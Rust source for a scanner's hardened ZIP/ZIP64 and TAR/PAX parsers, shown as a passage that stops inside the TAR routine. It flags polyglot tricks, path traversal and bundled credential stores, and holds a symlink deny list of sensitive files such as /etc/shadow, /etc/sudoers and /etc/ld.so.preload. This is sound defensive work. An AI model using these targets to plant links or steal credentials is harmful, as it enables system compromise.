// SPDX-License-Identifier: GPL-2.0-only
//! Stage 0 bounded archive format parsers: ZIP/ZIP64, TAR/PAX, AR (`.deb`), and CPIO.

use super::*;

// ---------------------------------------------------------------------------
// Tolerant ZIP & ZIP64 Parser (Central Directory + Local Header Fallback)
// ---------------------------------------------------------------------------
#[derive(Debug, Clone)]
pub(super) struct ZipEntry {
    pub(super) name: String,
    pub(super) flags: u16,
    pub(super) method: u16,
    pub(super) comp_size: u64,
    pub(super) uncomp_size: u64,
    pub(super) lfh_offset: u64,
    pub(super) central_pos: Option<usize>,
    pub(super) data_offset: Option<usize>,
}

/// Parse ZIP64 Extended Information Extra Field (header ID 0x0001).
pub(super) fn parse_zip64_extra(
    extra: &[u8],
    uncomp: &mut u64,
    comp: &mut u64,
    lfh_off: Option<&mut u64>,
) {
    let mut pos = 0usize;
    let mut steps = 0usize;
    while pos + 4 <= extra.len() && steps < 64 {
        steps += 1;
        let hid = read_u16_le(extra, pos).unwrap_or(0);
        let hlen = read_u16_le(extra, pos + 2).unwrap_or(0) as usize;
        pos += 4;
        let Some(field) = extra.get(pos..pos.saturating_add(hlen)) else {
            break;
        };
        if hid == 0x0001 {
            let mut fpos = 0usize;
            if *uncomp == 0xFFFF_FFFF {
                if let Some(v) = read_u64_le(field, fpos) {
                    *uncomp = v;
                    fpos += 8;
                }
            }
            if *comp == 0xFFFF_FFFF {
                if let Some(v) = read_u64_le(field, fpos) {
                    *comp = v;
                    fpos += 8;
                }
            }
            if let Some(off_ref) = lfh_off {
                if *off_ref == 0xFFFF_FFFF {
                    if let Some(v) = read_u64_le(field, fpos) {
                        *off_ref = v;
                    }
                }
            }
            return;
        }
        pos += hlen;
    }
}

const MAX_EOCDS_COLLECTED: usize = 16;

/// Collect valid ZIP EOCD candidates (`PK\x05\x06`), scanning the standard 66 KiB
/// tail window first and falling back to the extended 8 MiB polyglot window when
/// no EOF-aligned EOCD exists in the tail.
pub(super) fn find_zip_eocds(data: &[u8]) -> Vec<(usize, usize, u64, u64)> {
    let n = data.len();
    if n < 22 {
        return Vec::new();
    }
    let mut found = Vec::new();
    let mut has_exact_eof = false;
    // 1. Fast path: standard tail 66 KiB window
    let tail_start = n.saturating_sub(65557 + 1024);
    if let Some(tail) = data.get(tail_start..) {
        for rel in memmem::rfind_iter(tail, b"PK\x05\x06") {
            let pos = tail_start + rel;
            if let Some(res) = validate_eocd(data, pos) {
                let comment_len = read_u16_le(data, pos + 20).unwrap_or(0) as usize;
                if pos.saturating_add(22 + comment_len) == n {
                    has_exact_eof = true;
                }
                found.push(res);
                if found.len() >= MAX_EOCDS_COLLECTED {
                    return found;
                }
            }
        }
    }
    // 2. Extended polyglot path: search backward across up to 8 MiB (closes >66 KiB PDF tailpad!)
    if !has_exact_eof {
        let scan_end = n.min(MAX_CARVE_SCAN_BYTES);
        if scan_end > tail_start {
            if let Some(head) = data.get(..tail_start.min(scan_end)) {
                for rel in memmem::rfind_iter(head, b"PK\x05\x06") {
                    if let Some(res) = validate_eocd(data, rel) {
                        found.push(res);
                        if found.len() >= MAX_EOCDS_COLLECTED {
                            break;
                        }
                    }
                }
            }
        }
    }
    found
}

/// Select the primary EOCD from candidates: prefer an exact-EOF-aligned EOCD
/// (`pos + 22 + comment_len == data.len()`). When multiple exact-EOF EOCDs exist
/// (e.g. a decoy ZIP embedded inside the real ZIP's EOCD comment), pick the
/// earliest exact-EOF record so the outer real archive and its comment are both parsed.
fn select_primary_eocd(
    data: &[u8],
    eocds: &[(usize, usize, u64, u64)],
) -> Option<(usize, usize, u64, u64)> {
    let n = data.len();
    let earliest_exact = eocds
        .iter()
        .copied()
        .filter(|&(pos, _, _, _)| {
            let comment_len = read_u16_le(data, pos + 20).unwrap_or(0) as usize;
            pos.saturating_add(22 + comment_len) == n
        })
        .min_by_key(|&(pos, _, _, _)| pos);
    earliest_exact.or_else(|| eocds.iter().copied().max_by_key(|&(pos, _, _, _)| pos))
}

/// Find valid ZIP End-of-Central-Directory (`PK\x05\x06`) anywhere in the buffer
/// (exact-EOF-aligned EOCD first, then extended backward search up to 8 MiB).
pub(super) fn find_zip_eocd(data: &[u8]) -> Option<(usize, usize, u64, u64)> {
    let eocds = find_zip_eocds(data);
    select_primary_eocd(data, &eocds)
}

pub(super) fn validate_eocd(data: &[u8], pos: usize) -> Option<(usize, usize, u64, u64)> {
    if pos + 22 > data.len() {
        return None;
    }
    let total_entries = read_u16_le(data, pos + 10)? as usize;
    let cd_size = read_u32_le(data, pos + 12)? as u64;
    let cd_offset = read_u32_le(data, pos + 16)? as u64;
    // Check if ZIP64 EOCD locator (`PK\x06\x07`) sits 20 bytes before EOCD
    let mut final_entries = total_entries;
    let mut final_cd_size = cd_size;
    let mut final_cd_offset = cd_offset;

    if pos >= 20 && data.get(pos - 20..pos - 16) == Some(b"PK\x06\x07".as_slice()) {
        if let Some(z64_off_u64) = read_u64_le(data, pos - 12) {
            let z64_off = z64_off_u64 as usize;
            if z64_off.saturating_add(56) <= data.len() && data.get(z64_off..z64_off + 4) == Some(b"PK\x06\x06".as_slice()) {
                if let (Some(e), Some(sz), Some(co)) = (
                    read_u64_le(data, z64_off + 32),
                    read_u64_le(data, z64_off + 40),
                    read_u64_le(data, z64_off + 48),
                ) {
                    // Preserve the declared count for coverage reporting.
                    // The central directory loop separately bounds the work.
                    final_entries = usize::try_from(e).unwrap_or(usize::MAX);
                    final_cd_size = sz;
                    final_cd_offset = co;
                }
            }
        }
    }

    if final_cd_size == 0 || final_cd_size > data.len() as u64 {
        return None;
    }
    // Verify either cd_offset or (pos - cd_size) points to PK\x01\x02
    let direct_ok = (final_cd_offset as usize)
        .checked_add(4)
        .and_then(|end| data.get(final_cd_offset as usize..end))
        == Some(b"PK\x01\x02".as_slice());
    let delta_ok = (final_cd_size as usize) <= pos
        && data.get(pos - final_cd_size as usize..pos - final_cd_size as usize + 4)
            == Some(b"PK\x01\x02".as_slice());
    if direct_ok || delta_ok {
        Some((pos, final_entries, final_cd_size, final_cd_offset))
    } else {
        None
    }
}

pub(super) fn parse_zip_central_directory(
    data: &[u8],
    eocd_pos: usize,
    cd_size: u64,
    cd_offset: u64,
) -> (Vec<ZipEntry>, isize) {
    let mut entries = Vec::new();
    let cd_sz = cd_size as usize;
    let cd_off = cd_offset as usize;
    let (actual_cd_pos, prefix_delta): (usize, isize) =
        if data.get(cd_off..cd_off.saturating_add(4)) == Some(b"PK\x01\x02".as_slice()) {
            (cd_off, 0)
        } else if cd_sz <= eocd_pos
            && data.get(eocd_pos - cd_sz..eocd_pos - cd_sz + 4) == Some(b"PK\x01\x02".as_slice())
        {
            let actual = eocd_pos - cd_sz;
            (actual, (actual as isize).saturating_sub(cd_off as isize))
        } else {
            return (entries, 0);
        };

    let cd_end = actual_cd_pos.saturating_add(cd_sz).min(data.len());
    let mut pos = actual_cd_pos;
    while pos + 46 <= cd_end && entries.len() < MAX_CD_ENTRIES_SCANNED {
        if data.get(pos..pos + 4) != Some(b"PK\x01\x02".as_slice()) {
            break;
        }
        let method = read_u16_le(data, pos + 10).unwrap_or(0);
        let mut comp_size = read_u32_le(data, pos + 20).unwrap_or(0) as u64;
        let mut uncomp_size = read_u32_le(data, pos + 24).unwrap_or(0) as u64;
        let name_len = read_u16_le(data, pos + 28).unwrap_or(0) as usize;
        let extra_len = read_u16_le(data, pos + 30).unwrap_or(0) as usize;
        let comment_len = read_u16_le(data, pos + 32).unwrap_or(0) as usize;
        let mut lfh_offset = read_u32_le(data, pos + 42).unwrap_or(0) as u64;

        let name_start = pos + 46;
        let name_end = name_start.saturating_add(name_len);
        let extra_end = name_end.saturating_add(extra_len);
        let next_pos = extra_end.saturating_add(comment_len);
        if next_pos > cd_end {
            break;
        }
        let Some(name_bytes) = data.get(name_start..name_end) else {
            break;
        };
        let name = String::from_utf8_lossy(name_bytes).into_owned();
        if extra_len >= 4 && extra_end <= cd_end {
            if let Some(extra_slice) = data.get(name_end..extra_end) {
                parse_zip64_extra(
                    extra_slice,
                    &mut uncomp_size,
                    &mut comp_size,
                    Some(&mut lfh_offset),
                );
            }
        }
        entries.push(ZipEntry {
            name,
            flags: read_u16_le(data, pos + 8).unwrap_or(0),
            method,
            comp_size,
            uncomp_size,
            lfh_offset,
            central_pos: Some(pos),
            data_offset: None,
        });
        if next_pos <= pos {
            break;
        }
        pos = next_pos;
    }
    (entries, prefix_delta)
}

pub(super) fn fallback_scan_zip_lfhs(data: &[u8], start_at: usize) -> Vec<ZipEntry> {
    let mut entries = Vec::new();
    let scan_end = data.len().min(MAX_CARVE_SCAN_BYTES);
    let mut search = start_at;
    while search < scan_end && entries.len() < MAX_CD_ENTRIES_SCANNED {
        let Some(window) = data.get(search..scan_end) else {
            break;
        };
        let Some(rel) = memmem::find(window, b"PK\x03\x04") else {
            break;
        };
        let pos = search + rel;
        search = pos + 4;
        if pos + 30 > data.len() {
            break;
        }
        let method = read_u16_le(data, pos + 8).unwrap_or(0);
        let mut comp_size = read_u32_le(data, pos + 18).unwrap_or(0) as u64;
        let mut uncomp_size = read_u32_le(data, pos + 22).unwrap_or(0) as u64;
        let name_len = read_u16_le(data, pos + 26).unwrap_or(0) as usize;
        let extra_len = read_u16_le(data, pos + 28).unwrap_or(0) as usize;
        let name_start = pos + 30;
        let name_end = name_start.saturating_add(name_len);
        let data_off = name_end.saturating_add(extra_len);
        if name_len == 0 || name_len > 512 || data_off > data.len() {
            continue;
        }
        let Some(name_bytes) = data.get(name_start..name_end) else {
            continue;
        };
        let name = String::from_utf8_lossy(name_bytes).into_owned();
        if extra_len >= 4 {
            if let Some(extra_slice) = data.get(name_end..data_off) {
                parse_zip64_extra(extra_slice, &mut uncomp_size, &mut comp_size, None);
            }
        }
        entries.push(ZipEntry {
            name,
            flags: read_u16_le(data, pos + 6).unwrap_or(0),
            method,
            comp_size,
            uncomp_size,
            lfh_offset: pos as u64,
            central_pos: None,
            data_offset: Some(data_off),
        });
        if comp_size > 0 && (data_off as u64).saturating_add(comp_size) <= data.len() as u64 {
            search = data_off.saturating_add(comp_size as usize);
        }
    }
    entries
}

pub(super) fn decompress_zip_entry(
    data: &[u8],
    entry: &ZipEntry,
    prefix_delta: isize,
    state: &mut ScanState,
) -> Option<Vec<u8>> {
    if entry.flags & 1 != 0 {
        state.add_limit("archive:encrypted:zip".to_string());
        return None;
    }
    let central_crc = entry.central_pos.and_then(|pos| read_u32_le(data, pos + 16));
    let (data_off, comp_sz, uncomp_sz) = if let Some(cd) = entry.central_pos {
        let lfh_pos_isize = (entry.lfh_offset as isize).saturating_add(prefix_delta);
        if lfh_pos_isize < 0 {
            state.add_limit("archive:zip_lfh_oob".to_string());
            return None;
        }
        let lfh_pos = lfh_pos_isize as usize;
        if lfh_pos + 30 > data.len() || data.get(lfh_pos..lfh_pos + 4) != Some(b"PK\x03\x04".as_slice()) {
            state.add_limit("archive:zip_lfh_oob".to_string());
            return None;
        }
        if read_u16_le(data, lfh_pos + 6).is_some_and(|flags| flags & 1 != 0) {
            state.add_limit("archive:encrypted:zip".to_string());
            return None;
        }
        let name_len = read_u16_le(data, lfh_pos + 26).unwrap_or(0) as usize;
        let extra_len = read_u16_le(data, lfh_pos + 28).unwrap_or(0) as usize;
        let mut lfh_comp = read_u32_le(data, lfh_pos + 18).unwrap_or(0) as u64;
        let mut lfh_uncomp = read_u32_le(data, lfh_pos + 22).unwrap_or(0) as u64;
        let d_off = lfh_pos.saturating_add(30).saturating_add(name_len).saturating_add(extra_len);
        if d_off > data.len() {
            state.add_limit("archive:zip_lfh_oob".to_string());
            return None;
        }
        if extra_len >= 4 {
            let ex_start = lfh_pos + 30 + name_len;
            if let Some(extra_slice) = data.get(ex_start..d_off) {
                parse_zip64_extra(extra_slice, &mut lfh_uncomp, &mut lfh_comp, None);
            }
        }
        // Streaming writers can defer sizes and the CRC until after the payload.
        // Always compare the flags, method and original filename bytes.
        if read_u16_le(data, lfh_pos + 6) != Some(entry.flags)
            || read_u16_le(data, lfh_pos + 8) != Some(entry.method)
            || read_u16_le(data, cd + 28).map(usize::from) != Some(name_len)
            || data.get(lfh_pos + 30..lfh_pos + 30 + name_len)
                != data.get(cd + 46..cd + 46 + name_len)
            || (entry.flags & 8 == 0
                && (lfh_comp != entry.comp_size
                    || lfh_uncomp != entry.uncomp_size
                    || read_u32_le(data, lfh_pos + 14) != central_crc))
        {
            state.add_limit("archive:zip_header_mismatch".to_string());
        }
        let c = if entry.comp_size > 0 { entry.comp_size } else { lfh_comp };
        let u = if entry.uncomp_size > 0 { entry.uncomp_size } else { lfh_uncomp };
        (d_off, c, u)
    } else {
        (entry.data_offset?, entry.comp_size, entry.uncomp_size)
    };

    let cap = MAX_MEMBER_BYTES.min(state.remaining_bytes());
    if cap == 0 {
        state.add_limit(format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"));
        return None;
    }

    let available = data.get(data_off..)?;
    let comp_slice = if comp_sz == 0 {
        // A stored empty file has no payload. Never treat subsequent records
        // as its contents, even when a data descriptor cannot be resolved.
        let descriptor = entry.central_pos.is_none() && entry.flags & 8 != 0;
        if central_crc.is_some_and(|crc| crc != 0) {
            state.add_limit("archive:zip_crc_mismatch".to_string());
        }
        if uncomp_sz != 0 || descriptor {
            state.add_limit("archive:zip_size_unknown".to_string());
        }
        if !descriptor || entry.method == 0 {
            return None;
        }
        // Retain a bounded decoder probe for a streaming ZIP whose
        // compressed size would normally come from its missing directory.
        available.get(..available.len().min(MAX_MEMBER_BYTES))?
    } else if comp_sz > available.len() as u64 {
        state.add_limit("archive:zip_member_oob".to_string());
        return None;
    } else {
        available.get(..comp_sz as usize)?
    };

    if comp_sz > 0
        && uncomp_sz >= RATIO_MIN_OUTPUT_BYTES as u64
        && (uncomp_sz as f64 / comp_sz.max(1) as f64) > MAX_COMPRESSION_RATIO
    {
        state.add_limit("archive:ratio_exceeded:zip".to_string());
        return None;
    }

    let decoded = match entry.method {
        0 => {
            let take = comp_slice.len().min(cap);
            if take < comp_slice.len() {
                state.add_limit(format!("archive:member_size_capped:{cap}"));
            }
            comp_slice.get(..take).map(|s| s.to_vec())
        }
        8 => {
            let (out, lim) = safe_decompress_stream_bounded(comp_slice, Codec::RawDeflate, cap);
            if let Some(l) = lim {
                state.add_limit(l);
            }
            out
        }
        12 => {
            let (out, lim) = decode_bz2_bounded(comp_slice, cap);
            if let Some(l) = lim {
                state.add_limit(l);
            }
            out
        }
        14 => {
            let hint = if uncomp_sz > 0 && uncomp_sz <= cap as u64 {
                Some(uncomp_sz as usize)
            } else {
                None
            };
            let (out, lim) = decode_zip_method14_lzma(comp_slice, hint, cap);
            if let Some(l) = lim {
                state.add_limit(l);
            }
            out
        }
        93 => {
            let (out, lim) = decode_zstd_bounded(comp_slice, cap);
            if let Some(l) = lim {
                state.add_limit(l);
            }
            out
        }
        _ => {
            state.add_limit("archive:unsupported_method:zip".to_string());
            return None;
        }
    };
    if decoded.is_none() && uncomp_sz != 0 {
        state.add_limit("archive:decode_failed:zip".to_string());
    } else if entry.central_pos.is_some() && decoded.as_ref().is_some_and(|out| out.len() as u64 != uncomp_sz) {
        if uncomp_sz > cap as u64 {
            state.add_limit(format!("archive:member_size_capped:{cap}"));
        } else {
            state.add_limit("archive:zip_size_mismatch".to_string());
        }
    } else if let Some(expected) = central_crc {
        // Consistency check on the already-bounded view. Keep partial evidence.
        let mut crc = flate2::Crc::new();
        crc.update(decoded.as_deref().unwrap_or_default());
        if crc.sum() != expected {
            state.add_limit("archive:zip_crc_mismatch".to_string());
        }
    }
    decoded
}

pub(super) fn inspect_zip_bytes(
    data: &[u8],
    vprefix: &str,
    depth: usize,
    state: &mut ScanState,
    root_path: Option<&Path>,
    outer_polyglot_flagged: bool,
) -> bool {
    if depth >= MAX_RECURSION_DEPTH {
        state.add_limit(format!("archive:max_depth_reached:{MAX_RECURSION_DEPTH}"));
        return false;
    }

    let mut eocd_info: Option<(usize, usize)> = None;
    let eocds = find_zip_eocds(data);
    let primary_eocd = select_primary_eocd(data, &eocds);
    if eocds.len() > 1 {
        state.add_limit("archive:zip_multiple_eocd".to_string());
    }
    let (entries, prefix_delta) = if let Some((eocd_pos, total_entries, cd_size, cd_offset)) = primary_eocd {
        eocd_info = Some((eocd_pos, total_entries));
        if total_entries > MAX_CD_ENTRIES_SCANNED {
            state.add_limit(format!("archive:max_cd_entries_scanned:{MAX_CD_ENTRIES_SCANNED}"));
        }
        let (cd_entries, delta) = parse_zip_central_directory(data, eocd_pos, cd_size, cd_offset);
        if cd_entries.len() != total_entries.min(MAX_CD_ENTRIES_SCANNED) {
            state.add_limit("archive:zip_directory_incomplete".to_string());
        }
        if cd_entries.is_empty() {
            (fallback_scan_zip_lfhs(data, 0), 0)
        } else {
            (cd_entries, delta)
        }
    } else if let Some(pk) = data
        .get(..data.len().min(MAX_CARVE_SCAN_BYTES))
        .and_then(|s| memmem::find(s, b"PK\x03\x04"))
    {
        if pk == 0 {
            state.add_limit("archive:zip_directory_incomplete".to_string());
        }
        (fallback_scan_zip_lfhs(data, pk), 0)
    } else {
        return false;
    };

    // ZIP EOCD comment carving BEFORE empty-entries early return (handles 0-entry ZIPs carrying EOCD payloads)
    let mut eocd_comment_handled = false;
    if let Some((eocd_pos, _)) = eocd_info {
        let comment_len = read_u16_le(data, eocd_pos + 20).unwrap_or(0) as usize;
        let eocd_end = eocd_pos.saturating_add(22 + comment_len);
        if eocd_end > data.len() {
            state.add_limit("archive:zip_directory_incomplete".to_string());
        } else if eocd_end < data.len() {
            state.add_limit("archive:zip_trailing_data".to_string());
        }
        if comment_len >= 16 {
            let c_start = eocd_pos + 22;
            let c_end = c_start.saturating_add(comment_len.min(65_535)).min(data.len());
            if let Some(comment) = data.get(c_start..c_end).filter(|c| c.len() >= 16) {
                let mut search = 0usize;
                let mut elf_rel = None;
                while let Some(rel) = comment.get(search..).and_then(|s| memmem::find(s, b"\x7fELF")) {
                    let pos = search.saturating_add(rel);
                    if is_valid_elf_at(comment, pos) {
                        elf_rel = Some(pos);
                        break;
                    }
                    search = pos.saturating_add(4);
                }
                if let Some(rel) = elf_rel {
                    eocd_comment_handled = true;
                    let elf_slice = comment.get(rel..).unwrap_or(comment);
                    let elf_off = c_start.saturating_add(rel);
                    state.add_signal(
                        "polyglot.zip_eocd_comment_elf",
                        8.5,
                        format!(
                            "ZIP EOCD comment embeds ELF binary ({} B at offset {elf_off})",
                            elf_slice.len()
                        ),
                    );
                    state.add_view(format!("{vprefix}!zip_eocd_comment_elf@{elf_off}"), elf_slice);
                } else {
                    eocd_comment_handled = true;
                    let c_tag = format!("{vprefix}!zip_eocd_comment@{c_start}");
                    state.add_member(c_tag, comment, "", depth + 1);
                }
            }
        }
        // Check for concatenated leading ZIP archive before primary CD's LFH base.
        let min_lfh = entries
            .iter()
            .filter_map(|e| usize::try_from(e.lfh_offset as i128 + prefix_delta as i128).ok())
            .min()
            .unwrap_or(0);
        if depth < 2 && min_lfh >= 22 && data.starts_with(b"PK\x03\x04") {
            if let Some(prefix_zip) = data.get(..min_lfh) {
                if memmem::find(prefix_zip, b"PK\x05\x06").is_some() {
                    state.add_signal(
                        "polyglot.concatenated_zip",
                        7.0,
                        format!("Archive prepends an earlier ZIP stream ({min_lfh} B) before final Central Directory"),
                    );
                    inspect_zip_bytes(prefix_zip, &format!("{vprefix}!concat_zip@0"), depth + 1, state, root_path, true);
                }
            }
        }
    }

    if entries.is_empty() {
        return eocd_comment_handled;
    }

    // Check prefixed ZIP bypass (non-zero offset ZIP with non-benign extension)
    if depth == 0 && !outer_polyglot_flagged {
        let first_pk = data
            .get(..data.len().min(65536))
            .and_then(|s| memmem::find(s, b"PK\x03\x04"))
            .unwrap_or(0);
        if first_pk > 0 {
            let ext = root_path
                .and_then(|p| p.extension())
                .and_then(|e| e.to_str())
                .map(|e| format!(".{}", e.to_ascii_lowercase()))
                .unwrap_or_default();
            let prefix_head = data.get(..first_pk.min(256)).unwrap_or(&[]);
            let first_line = prefix_head.split(|&b| b == b'\n').next().unwrap_or(&[]);
            let shebang_has_python = first_line
                .windows(6)
                .any(|w| w.eq_ignore_ascii_case(b"python"));
            let is_benign_zipapp = ZIP_PREFIX_BENIGN_EXTS.contains(&ext.as_str())
                && first_line.starts_with(b"#!")
                && first_pk <= 256
                && shebang_has_python;
            if !is_benign_zipapp {
                state.add_signal(
                    "polyglot.prefixed_zip",
                    7.0,
                    format!("ZIP archive prefixed with {first_pk} leading non-ZIP bytes"),
                );
            }
        }
    }

    // Path traversal & 3-family private credential collection check across all scanned entries (up to 512)
    let mut sanitized_names = Vec::with_capacity(entries.len());
    for e in &entries {
        let (safe_name, is_trav) = check_and_sanitize_member_name(&e.name);
        if is_trav {
            state.add_limit("archive:path_traversal_rejected".to_string());
            state.add_signal(
                "archive.path_traversal",
                2.0,
                format!("Archive member contains path traversal: {}", e.name),
            );
        }
        sanitized_names.push(safe_name);
    }

    let cred_fams = classify_cred_families(
        entries.iter().filter(|e| e.uncomp_size > 0 && !e.name.ends_with('/'))
            .map(|e| e.name.as_str()),
    );
    state.cred_families.extend(cred_fams.iter().copied());
    if cred_fams.len() >= 3 {
        let mut sorted: Vec<&str> = cred_fams.into_iter().collect();
        sorted.sort_unstable();
        state.add_signal(
            "archive.private_stores_v2",
            8.5,
            format!(
                "Archive bundles {} distinct private credential store families: {}",
                sorted.len(),
                sorted.join(", ")
            ),
        );
    }

    // Prioritize interesting members for bounded decompression
    let mut order: Vec<usize> = (0..entries.len()).collect();
    order.sort_by_key(|&i| {
        let prio = entries.get(i).map_or(2, |e| member_priority(&e.name));
        (prio, i)
    });

    for idx in order {
        if state.members_inspected >= MAX_MEMBERS_INSPECTED {
            state.add_limit(format!("archive:max_members_inspected:{MAX_MEMBERS_INSPECTED}"));
            break;
        }
        if state.remaining_bytes() == 0 {
            state.add_limit(format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"));
            break;
        }
        let Some(entry) = entries.get(idx) else {
            continue;
        };
        if entry.name.ends_with('/') {
            continue;
        }
        state.members_inspected += 1;
        if let Some(content) = decompress_zip_entry(data, entry, prefix_delta, state) {
            let Some(safe_name) = sanitized_names.get(idx) else {
                continue;
            };
            let sub_vname = format!("{vprefix}!zip:{safe_name}");
            state.add_member(sub_vname, &content, safe_name, depth + 1);
        }
    }

    true
}

// ---------------------------------------------------------------------------
// POSIX / GNU TAR Unpacker
// ---------------------------------------------------------------------------
pub(super) fn parse_tar_size(raw: &[u8]) -> Option<usize> {
    let (&first, rest) = raw.split_first()?;
    if first == 0x80 {
        return rest.iter().try_fold(0usize, |n, &byte| {
            n.checked_mul(256)?.checked_add(usize::from(byte))
        });
    }
    let text = std::str::from_utf8(raw).ok()?;
    usize::from_str_radix(text.trim_matches(['\0', ' ']), 8).ok()
}

// At an arbitrary offset, a short TAR marker can be ordinary prose. Keep
// damaged archives eligible when a size, version or checksum corroborates it.
// Known container boundaries continue to use the full parser directly.
pub(super) fn plausible_embedded_tar(data: &[u8]) -> bool {
    let Some(header) = data.get(..512) else {
        return false;
    };
    header.get(124..136).and_then(parse_tar_size).is_some()
        || matches!(header.get(257..265), Some(b"ustar\x0000" | b"ustar  \0"))
        || tar_checksum_valid(header)
}

// Share the byte and member accounting across uncompressed archive formats.
pub(super) fn inspect_plain_members(
    data: &[u8],
    vprefix: &str,
    format: &str,
    depth: usize,
    state: &mut ScanState,
    mut members: Vec<(String, usize, usize)>,
) {
    members.sort_by_key(|(name, _, _)| member_priority(name));
    for (safe_name, dstart, dend) in members {
        if state.members_inspected >= MAX_MEMBERS_INSPECTED {
            state.add_limit(format!("archive:max_members_inspected:{MAX_MEMBERS_INSPECTED}"));
            break;
        }
        let head_probe = data
            .get(dstart..dend.min(dstart.saturating_add(512)))
            .unwrap_or(&[]);
        let member_limit = if looks_like_container(head_probe, &safe_name) {
            MAX_CONTAINER_STREAM_BYTES
        } else {
            MAX_MEMBER_BYTES
        };
        let cap = member_limit.min(state.remaining_bytes());
        if cap == 0 {
            state.add_limit(format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"));
            break;
        }
        state.members_inspected += 1;
        if dend.saturating_sub(dstart) > cap {
            state.add_limit(format!("archive:member_size_capped:{cap}"));
        }
        let Some(slice) = data.get(dstart..dend.min(dstart.saturating_add(cap))) else {
            continue;
        };
        let sub_vname = format!("{vprefix}!{format}:{safe_name}");
        let prev_deb = state.in_deb_data_tar;
        if format == "tar" {
            state.in_deb_data_tar = false;
        }
        state.add_member(sub_vname, slice, &safe_name, depth + 1);
        state.in_deb_data_tar = prev_deb;
    }
}

pub(super) const MAX_PAX_HEADER_BYTES: usize = 16 * 1024;
pub(super) const MAX_PAX_RECORDS: usize = 128;
pub(super) const MAX_GNU_LONGNAME_BYTES: usize = 4096;

#[derive(Default)]
pub(super) struct PaxMeta {
    pub(super) path: Option<String>,
    pub(super) linkpath: Option<String>,
    pub(super) size: Option<Result<usize, ()>>,
}

impl PaxMeta {
    fn is_empty(&self) -> bool {
        self.path.is_none() && self.linkpath.is_none() && self.size.is_none()
    }
}

pub(super) fn parse_pax_records(raw: &[u8], out: &mut PaxMeta) -> bool {
    let mut offset = 0usize;
    let mut records = 0usize;
    while offset < raw.len() {
        if records >= MAX_PAX_RECORDS {
            return false;
        }
        let Some(rest) = raw.get(offset..) else {
            return false;
        };
        let Some(space_rel) = rest.iter().position(|&b| b == b' ') else {
            return false;
        };
        let Some(len_bytes) = rest.get(..space_rel) else {
            return false;
        };
        let Ok(len_str) = std::str::from_utf8(len_bytes) else {
            return false;
        };
        let Ok(rec_len) = len_str.parse::<usize>() else {
            return false;
        };
        if rec_len < space_rel.saturating_add(3) || rec_len > rest.len() {
            return false;
        }
        let Some(rec) = rest.get(..rec_len) else {
            return false;
        };
        if rec.last() != Some(&b'\n') {
            return false;
        }
        let Some(kv) = rec.get(space_rel + 1..rec_len - 1) else {
            return false;
        };
        let Some(eq_rel) = kv.iter().position(|&b| b == b'=') else {
            return false;
        };
        let key = kv.get(..eq_rel).unwrap_or(&[]);
        let val = kv.get(eq_rel + 1..).unwrap_or(&[]);
        match key {
            b"path" => {
                if val.is_empty() {
                    out.path = None;
                } else {
                    out.path = Some(String::from_utf8_lossy(val).into_owned());
                }
            }
            b"linkpath" => {
                if val.is_empty() {
                    out.linkpath = None;
                } else {
                    out.linkpath = Some(String::from_utf8_lossy(val).into_owned());
                }
            }
            b"size" => {
                if val.is_empty() {
                    out.size = None;
                } else {
                    let parsed = std::str::from_utf8(val)
                        .ok()
                        .and_then(|s| s.parse::<usize>().ok());
                    out.size = Some(parsed.ok_or(()));
                }
            }
            _ => {}
        }
        records += 1;
        offset = offset.saturating_add(rec_len);
    }
    true
}

pub(super) fn is_safe_tar_symlink_target(member_name: &str, link_target: &str, allow_abs_deb: bool) -> bool {
    if link_target.is_empty()
        || link_target.bytes().any(|b| b == 0 || b == b'\\' || b < 0x20 || b == 0x7F)
    {
        return false;
    }
    if link_target.starts_with('/') {
        if !allow_abs_deb {
            return false;
        }
        let parts: Vec<&str> = link_target
            .split('/')
            .filter(|p| !p.is_empty() && *p != ".")
            .collect();
        if parts.contains(&"..") {
            return false;
        }
        let norm_abs = format!("/{}", parts.join("/"));
        if norm_abs.starts_with("/etc/cron") || norm_abs.starts_with("/etc/pam") {
            return false;
        }
        const SENSITIVE: &[&str] = &[
            "/etc/shadow", "/etc/gshadow", "/etc/sudoers", "/etc/ld.so.preload",
            "/etc/systemd", "/root", "/home", "/proc", "/sys", "/dev",
        ];
        return !SENSITIVE
            .iter()
            .any(|pfx| norm_abs == *pfx || norm_abs.starts_with(&format!("{pfx}/")));
    }
    let member_norm = member_name.replace('\\', "/");
    let mut depth: usize = member_norm
        .split('/')
        .filter(|p| !p.is_empty() && *p != ".")
        .count()
        .saturating_sub(1);
    for part in link_target.split('/') {
        if part.is_empty() || part == "." {
            continue;
        }
        if part == ".." {
            if depth == 0 {
                return false;
            }
            depth -= 1;
        } else {
            depth += 1;
        }
    }
    true
}

pub(super) fn inspect_tar_bytes(data: &[u8], vprefix: &str, depth: usize, state: &mut ScanState) -> bool {
    if depth >= MAX_RECURSION_DEPTH {
        state.add_limit(format!("archive:max_depth_reached:{MAX_RECURSION_DEPTH}"));
        return false;
    }
    if !is_valid_tar_header(data) {
        return false;
    }

    let mut pos = 0usize;
    let n = data.len();
    let mut member_names = Vec::new();
    let mut members: Vec<(String, usize, usize)> = Vec::new();
    let mut global_pax = PaxMeta::default();
    let mut pending_pax = PaxMeta::default();
    let mut pending_longname: Option<String> = None;

    let mut headers = 0usize;
    while headers < MAX_CD_ENTRIES_SCANNED {
        let Some(hdr) = data.get(pos..pos.saturating_add(512)) else {
            break;
        };
        if hdr.iter().all(|&b| b == 0) {
            break;
        }
        if !is_valid_tar_header(hdr) {
            break;
        }
        headers += 1;
        if !tar_checksum_valid(hdr) {
            state.add_limit("archive:tar_checksum".to_string());
        }

        let typeflag = hdr.get(156).copied().unwrap_or(0);
        let hdr_size = hdr.get(124..136).and_then(parse_tar_size);
        let data_start = pos.saturating_add(512);

        // Metadata headers (POSIX PAX 'x'/'g' and GNU LongName 'L') apply to subsequent member(s).
        if matches!(typeflag, b'x' | b'g') {
            let Some(size) = hdr_size else {
                state.add_limit("archive:tar_invalid_size".to_string());
                break;
            };
            if size > n.saturating_sub(data_start) {
                state.add_limit("archive:tar_member_oob".to_string());
                break;
            }
            if size > MAX_PAX_HEADER_BYTES {
                state.add_limit("archive:tar_pax_oversized".to_string());
            } else if let Some(pax_bytes) = data.get(data_start..data_start.saturating_add(size)) {
                let target = if typeflag == b'g' {
                    &mut global_pax
                } else {
                    &mut pending_pax
                };
                if !parse_pax_records(pax_bytes, target) {
